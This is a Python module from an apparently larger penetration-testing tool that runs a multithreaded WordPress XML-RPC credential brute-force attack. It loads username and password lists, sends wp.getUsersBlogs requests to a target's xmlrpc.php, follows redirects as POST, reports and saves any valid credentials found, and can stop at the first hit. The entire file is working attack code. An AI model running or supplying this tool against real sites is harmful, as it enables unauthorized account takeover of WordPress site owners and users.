"""WordPress XML-RPC credential validation mode."""

from __future__ import annotations

import os
import shutil
import signal
import threading
import time
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any, Dict, List, Optional
from urllib.parse import urljoin
from xml.sax.saxutils import escape as xml_escape

from ..core.http_client import create_session, detect_scheme, require_requests
from ..core.validators import validate_non_negative_float, validate_positive_int, validate_url_or_host
from ..output import Fore, Style, pretty_banner, tqdm

try:
    import requests
except ImportError:
    requests = None  # type: ignore[assignment]


class XmlRpcScanner:
    """WordPress xmlrpc.php endpoint check using wp.getUsersBlogs method."""

    XML_TEMPLATE = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<methodCall>\n"
        "  <methodName>wp.getUsersBlogs</methodName>\n"
        "  <params>\n"
        "    <param><value><string>{}</string></value></param>\n"
        "    <param><value><string>{}</string></value></param>\n"
        "  </params>\n"
        "</methodCall>"
    )

    def __init__(
        self,
        url: str,
        userfile: str,
        passfile: str,
        threads: int = 10,
        delay: float = 0.0,
        timeout: int = 10,
        proxy_url: str = "",
        insecure: bool = False,
        output: Optional[str] = None,
        stop_on_first: bool = False,
        quiet: bool = False,
        no_progress: bool = False,
        no_color: bool = False,
        debug: bool = False,
    ) -> None:
        validate_url_or_host(url)
        self.threads = validate_positive_int("--threads", int(threads))
        self.delay = validate_non_negative_float("--delay", float(delay))
        self.timeout = validate_positive_int("--timeout", int(timeout))

        if not url.startswith(("http://", "https://")):
            url = detect_scheme(url, no_color=no_color)
        self.url = url.rstrip("/")
        if not self.url.endswith("xmlrpc.php"):
            self.url = self.url + "/xmlrpc.php"

        self.proxy_url = proxy_url
        self.insecure = insecure
        self.output = output
        self.stop_on_first = stop_on_first
        self.quiet = quiet
        self.no_progress = no_progress
        self.no_color = no_color
        self.debug = debug

        self._stop = threading.Event()
        self._lock = threading.Lock()
        self._print_lock = threading.Lock()
        self._tls = threading.local()
        self.results: List[Dict[str, Any]] = []
        self.attempt_counter = 0
        self.error_counter = 0
        self.http_status_counts: Counter[int] = Counter()
        self.non_auth_faults: Counter[str] = Counter()
        self.last_error: str = ""

        if not userfile or not str(userfile).strip():
            raise ValueError("Username or username list (-U/--username) is required.")
        if not passfile or not str(passfile).strip():
            raise ValueError("Password or password list (-P/--password) is required.")

        user_path = os.path.expanduser(userfile)
        if os.path.exists(user_path):
            with open(user_path, encoding="utf-8", errors="ignore") as f:
                self.users = [l.rstrip("\r\n") for l in f if l.strip()]
        else:
            self.users = [userfile]

        pass_path = os.path.expanduser(passfile)
        if os.path.exists(pass_path):
            with open(pass_path, encoding="utf-8", errors="ignore") as f:
                # Preserve leading/trailing spaces in passwords while stripping line endings
                self.passwords = [l.rstrip("\r\n") for l in f if l.rstrip("\r\n") != ""]
        else:
            self.passwords = [passfile]

        self.total = len(self.users) * len(self.passwords)
        try:
            signal.signal(signal.SIGINT, lambda s, f: self._stop.set())
        except (OSError, ValueError):
            pass

    def _make_session(self) -> Any:
        return create_session(
            insecure=self.insecure,
            proxy_url=self.proxy_url,
            default_headers={"Content-Type": "text/xml; charset=utf-8"},
        )

    def _get_thread_session(self) -> Any:
        sess = getattr(self._tls, "session", None)
        if sess is None:
            sess = self._make_session()
            self._tls.session = sess
        return sess

    def _col(self, s: str, col: str, bright: bool = False) -> str:
        if self.no_color:
            return s
        return (Style.BRIGHT if bright else "") + col + s + Style.RESET_ALL

    def _build_payload(self, username: str, password: str) -> str:
        """Build XML-RPC payload with proper XML entity escaping."""
        return self.XML_TEMPLATE.format(xml_escape(username), xml_escape(password))

    def _post_preserving_method(self, session: Any, payload_bytes: bytes) -> Any:
        """POST XML payload, re-POSTing across 301/302/307/308 redirects instead of downgrading to GET."""
        target = self.url
        resp = None
        for _ in range(4):
            resp = session.post(
                target,
                data=payload_bytes,
                timeout=self.timeout,
                allow_redirects=False,
            )
            if resp.status_code in (301, 302, 303, 307, 308):
                loc = resp.headers.get("Location", "") if hasattr(resp, "headers") else ""
                if not loc:
                    return resp
                target = urljoin(target, loc)
                continue
            return resp
        return resp

    def _try_cred(self, username: str, password: str, pbar: Any) -> bool:
        """Return True if XML-RPC response indicates valid credentials."""
        if self._stop.is_set():
            return False
        if self.delay > 0:
            time.sleep(self.delay)
        payload_bytes = self._build_payload(username, password).encode("utf-8")
        session = self._get_thread_session()
        try:
            resp = self._post_preserving_method(session, payload_bytes)
        except Exception as exc:
            with self._lock:
                self.error_counter += 1
                self.last_error = str(exc)
            if self.debug:
                tqdm.write(self._col(f"  [XMLRPC ERR] {exc}", Fore.RED))
            if pbar:
                pbar.update(1)
            return False

        with self._lock:
            self.attempt_counter += 1
            self.http_status_counts[resp.status_code] += 1
        if pbar:
            pbar.update(1)

        if resp.status_code != 200:
            return False

        body = resp.text or ""
        body_low = body.lower()
        if "<fault>" in body_low or "<name>faultcode</name>" in body_low:
            if "incorrect username or password" not in body_low and "403" not in body_low:
                with self._lock:
                    if "disabled" in body_low:
                        self.non_auth_faults["xmlrpc_disabled"] += 1
                    elif "parse error" in body_low or "not well formed" in body_low:
                        self.non_auth_faults["xml_parse_error"] += 1
                    else:
                        self.non_auth_faults["other_fault"] += 1
            return False

        if "incorrect username or password" in body_low:
            return False

        return "<methodresponse>" in body_low and ("<params" in body_low or "blogid" in body_low)

    def run(self) -> List[Dict[str, Any]]:
        """Execute XML-RPC credential checks."""
        require_requests()
        tw = shutil.get_terminal_size((100, 24)).columns
        rst_all = "" if self.no_color else Style.RESET_ALL
        div = ("" if self.no_color else Fore.CYAN) + ("=" * tw) + rst_all

        if not self.quiet:
            tqdm.write(pretty_banner(self.no_color))
        tqdm.write(div)
        tqdm.write(self._col("  [XMLRPC] WordPress XML-RPC Brute Force", Fore.RED, True))
        tqdm.write(f"  {'Target':<12} {self.url}")
        tqdm.write(f"  {'Users':<12} {len(self.users)}")
        tqdm.write(f"  {'Passwords':<12} {len(self.passwords)}")
        tqdm.write(f"  {'Total':<12} {self.total} combinations  |  Threads: {self.threads}")
        tqdm.write(div)

        pbar = tqdm(total=self.total, desc="  xmlrpc", unit="req", leave=False) if not self.no_progress else None

        def _worker(username: str, password: str) -> None:
            if self._stop.is_set():
                return
            if self._try_cred(username, password, pbar):
                entry = {"username": username, "password": password, "url": self.url}
                with self._lock:
                    self.results.append(entry)
                with self._print_lock:
                    if pbar:
                        pbar.clear()
                    tqdm.write("")
                    tqdm.write(self._col("  [+] VALID CREDENTIALS FOUND!", Fore.GREEN, True))
                    tqdm.write(self._col(f"      Username : {username}", Fore.GREEN))
                    tqdm.write(self._col(f"      Password : {password}", Fore.GREEN))
                    tqdm.write(self._col(f"      Target   : {self.url}", Fore.GREEN))
                if self.stop_on_first:
                    self._stop.set()

        try:
            tasks = [(u, p) for u in self.users for p in self.passwords]
            with ThreadPoolExecutor(max_workers=self.threads) as ex:
                futs = [ex.submit(_worker, u, p) for u, p in tasks]
                for fut in as_completed(futs):
                    if self._stop.is_set():
                        for ff in futs:
                            ff.cancel()
                        break
                    try:
                        fut.result()
                    except Exception:
                        pass
        finally:
            if pbar:
                pbar.close()

        tqdm.write(div)
        if self.results:
            tqdm.write(self._col(f"  [XMLRPC] {len(self.results)} valid credential(s) found!", Fore.GREEN, True))
        else:
            tqdm.write(self._col("  [XMLRPC] No valid credentials found.", Fore.RED))

        # Surface hidden transport/WAF/server errors so failures aren't misread as wrong passwords
        if self.error_counter > 0:
            tqdm.write(
                self._col(
                    f"  [WARN] {self.error_counter} request(s) failed with connection/TLS/timeout errors"
                    + (f" ({self.last_error[:100]})" if self.last_error else ""),
                    Fore.YELLOW,
                )
            )
        non_200 = {code: cnt for code, cnt in self.http_status_counts.items() if code != 200}
        if non_200:
            summary = ", ".join(f"HTTP {code}: {cnt}" for code, cnt in sorted(non_200.items()))
            tqdm.write(
                self._col(
                    f"  [WARN] Non-200 responses received ({summary}) — endpoint may be blocked, disabled, or rate-limited.",
                    Fore.YELLOW,
                )
            )
        if self.non_auth_faults:
            fault_summary = ", ".join(f"{k}: {v}" for k, v in sorted(self.non_auth_faults.items()))
            tqdm.write(
                self._col(
                    f"  [WARN] Non-auth XML-RPC faults returned ({fault_summary}).",
                    Fore.YELLOW,
                )
            )

        tqdm.write(f"  [XMLRPC] {self.attempt_counter}/{self.total} combinations tested")
        if self.output and self.results:
            lines = [f"{r['username']}:{r['password']}" for r in self.results]
            with open(self.output, "w", encoding="utf-8") as f:
                f.write("\n".join(lines) + "\n")
            tqdm.write(self._col(f"  [OUTPUT] Saved to {self.output}", Fore.GREEN))
        return self.results
